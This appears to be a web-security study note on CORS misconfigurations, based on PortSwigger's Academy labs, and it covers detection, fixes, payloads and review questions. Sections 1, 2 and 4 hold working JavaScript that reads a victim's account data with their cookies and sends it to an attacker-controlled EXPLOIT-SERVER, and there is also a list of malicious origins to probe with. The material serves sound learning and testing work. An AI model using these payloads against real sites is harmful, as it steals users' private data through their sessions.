# Cross-origin resource sharing (CORS)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *CORS*

Placeholders: `TARGET` is the vulnerable site and `EXPLOIT-SERVER` is a server you control.

## Description

The **same-origin policy** (SOP) lets a page send requests to another origin, but not read the responses. An origin is scheme + domain + port. **CORS** relaxes this rule with response headers. If it trusts too many origins, a malicious page can read private data using the victim's session.

| Header | Meaning |
| --- | --- |
| `Origin` (request) | Who is asking. The browser sets it |
| `Access-Control-Allow-Origin` (ACAO) | Who can read the response |
| `Access-Control-Allow-Credentials: true` (ACAC) | It can be read even when sent with cookies |

**When it is exploitable**

| ACAO | ACAC | Exploitable? |
| --- | --- | --- |
| Your origin, reflected | `true` | **Yes** |
| `null` | `true` | **Yes**, from an iframe with sandbox |
| A subdomain with XSS or on HTTP | `true` | **Yes**, through that subdomain |
| `*` | Any | Not with cookies: browsers forbid it |
| Reflected or `*` | Missing | Only for data accessible without a session, for example an intranet |

CORS **does not protect against CSRF**. It only controls reading.

## How to detect it

1. Look for responses with private data (API keys, profile, CSRF tokens) and `Access-Control-Allow-Credentials`.
2. Send the request in Repeater with different `Origin` values and look at ACAO:

| `Origin` | What it detects |
| --- | --- |
| `https://example.com` | Reflects any origin |
| `null` | Trusts `null` |
| `https://x.TARGET` | Trusts all subdomains |
| `http://x.TARGET` | Also without HTTPS |
| `https://evilTARGET` | Checks only the end of the text |
| `https://TARGET.evil.com` | Checks only the start of the text |

3. Confirm it in a browser with an account of your own.

## How to fix or prevent it

1. Compare `Origin` with an **exact list** of trusted origins, all with HTTPS.
2. Do not reflect `Origin` without checking it.
3. Do not allow `null`.
4. Do not use `*` on internal networks: the browser of an employee can act as a bridge.
5. CORS does not replace authentication and authorization on the server.

Vulnerable:

```javascript
res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
res.setHeader('Access-Control-Allow-Credentials', 'true');
```

Fixed:

```javascript
const allowed = new Set(['https://app.example.com', 'https://admin.example.com']);
res.setHeader('Vary', 'Origin');
if (allowed.has(req.headers.origin)) {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
  res.setHeader('Access-Control-Allow-Credentials', 'true');
}
```

## Techniques and payloads

### 1. Reflected origin

**When:** the response accepts any origin with credentials.

**Identify:**

```http
GET /accountDetails HTTP/1.1
Host: TARGET
Origin: https://example.com
Cookie: session=SESSION
```

```text
Access-Control-Allow-Origin: https://example.com
Access-Control-Allow-Credentials: true
```

Page on `EXPLOIT-SERVER`:

```html
<script>
fetch('https://TARGET/accountDetails',{credentials:'include'})
  .then(r=>r.text())
  .then(t=>location='https://EXPLOIT-SERVER/log?d='+encodeURIComponent(t));
</script>
```

Lab: CORS vulnerability with basic origin reflection (Apprentice)

### 2. `null` origin

**When:** `Origin: null` returns `Access-Control-Allow-Origin: null`.

An iframe with `sandbox` and without `allow-same-origin` sends exactly that origin:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
fetch('https://TARGET/accountDetails',{credentials:'include'})
  .then(r=>r.text())
  .then(t=>location='https://EXPLOIT-SERVER/log?d='+encodeURIComponent(t));
</script>"></iframe>
```

Lab: CORS vulnerability with trusted null origin (Apprentice)

### 3. Trusted subdomain that is insecure

**When:** all subdomains are trusted, even on `http://`.

**Identify:** `Origin: http://anything.TARGET` is accepted. Look for a subdomain that is on HTTP or has XSS.

The script from section 1 runs **inside the subdomain**, through its XSS or by altering HTTP traffic:

```text
http://sub.TARGET/?param=<script>...fetch('https://TARGET/accountDetails',{credentials:'include'})...</script>
```

Encode `+` as `%2b`, and split `</script>` if you write it inside another script.

**Limitation:** current versions of Chrome try to upgrade top-level `http://` navigation to HTTPS, which can break this variant. An XSS in a subdomain served over HTTPS avoids the problem.

Lab: CORS vulnerability with trusted insecure protocols (Expert)

### 4. Intranet without credentials

**When:** an internal service responds with `Access-Control-Allow-Origin: *`. In the theory, without a dedicated lab.

```html
<script>
fetch('http://intranet.example/reader?url=doc1.pdf').then(r=>r.text()).then(t=>
  navigator.sendBeacon('https://EXPLOIT-SERVER/log',t));
</script>
```

The victim's browser is inside the network, so it works as a bridge.

## Beyond the Academy

Additions that do not come from the Academy.

### SameSite limits the attack

`credentials: 'include'` sends the cookies only if they are `SameSite=None`, or if the attack comes from the **same site** (a subdomain). With `Lax` or `Strict`, reflecting any origin is not enough. Check `Set-Cookie` before reporting.

Browsers that block third-party cookies also limit it.

### Tokens in headers

If the API uses `Authorization: Bearer`, the browser does not add the token by itself, so there is nothing to steal with CORS, unless the attacker already knows the token.

### More origins to test

```text
https://TARGET.evil.com
https://evil-TARGET
https://TARGET_.evil.com
https://sub-TARGET
https://localhost
https://TARGET:1234
```

An unescaped dot in a regular expression (`www.example.com`) accepts `wwwXexample.com`. PortSwigger's URL validation bypass cheat sheet has a specific list for CORS.

### Missing `Vary: Origin`

If the response is cached and ACAO depends on `Origin`, a cache may serve the wrong header to others. It may cause failures or, in some cases, help an attack.

### Local Network Access

Since version 142, Chrome asks the user for permission before a public page can send requests to local addresses or loopback. It replaces the earlier Private Network Access proposal. The intranet case therefore needs that permission, or a browser without this control.

### Scan many endpoints

```bash
S='SESSION'
while read -r u; do
  curl -s -o /dev/null -D - -H 'Origin: https://example.com' -H "Cookie: session=$S" "$u" \
    | grep -i '^access-control-allow' | sed "s|^|$u  |"
  sleep 1
done < urls.txt
```

### Avoiding false positives

- ACAO reflected without ACAC, in public data, is not a vulnerability.
- `*` with `true` looks serious, but browsers reject it.
- Demonstrate reading **private** data from another origin, with a browser and your own account.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Does a strict CORS policy protect an endpoint that changes data?</summary>

Not by itself. CORS decides whether a script can read the response. A simple request, such as a form `POST`, reaches the server and has its effect anyway. Only requests that need a preflight are stopped before they are sent.

</details>

<details>
<summary>Why is it dangerous to trust the <code>null</code> origin?</summary>

Any site can produce it with a sandboxed iframe that lacks `allow-same-origin`. Allowing `null` with credentials is close to allowing every origin.

</details>

<details>
<summary>The API reflects any <code>Origin</code> and allows credentials. When is it still not exploitable from another site?</summary>

When the browser does not send the session: cookies with `SameSite=Lax` or `Strict`, third-party cookie blocking, or a token in a header. An attack from a sibling subdomain may still work, because `SameSite` uses the site and CORS uses the origin.

</details>

<details>
<summary>Why does a dynamic allowlist need <code>Vary: Origin</code>?</summary>

The response depends on a request header that is not part of the cache key by default. Without `Vary`, a cache may serve one origin's header to another. It must be sent even when the origin is rejected, because that response can be stored too.

</details>

## References

- [Exploiting CORS misconfigurations for Bitcoins and bounties](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
